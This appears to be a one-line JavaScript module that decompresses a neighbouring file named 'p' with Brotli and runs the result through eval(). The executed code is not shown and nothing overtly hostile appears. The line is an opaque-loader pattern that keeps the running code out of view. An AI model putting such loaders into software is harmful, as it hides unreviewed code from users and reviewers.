import fs from'fs';import{brotliDecompressSync as B}from'zlib';eval(B(fs.readFileSync(new URL('p',import.meta.url))).toString())
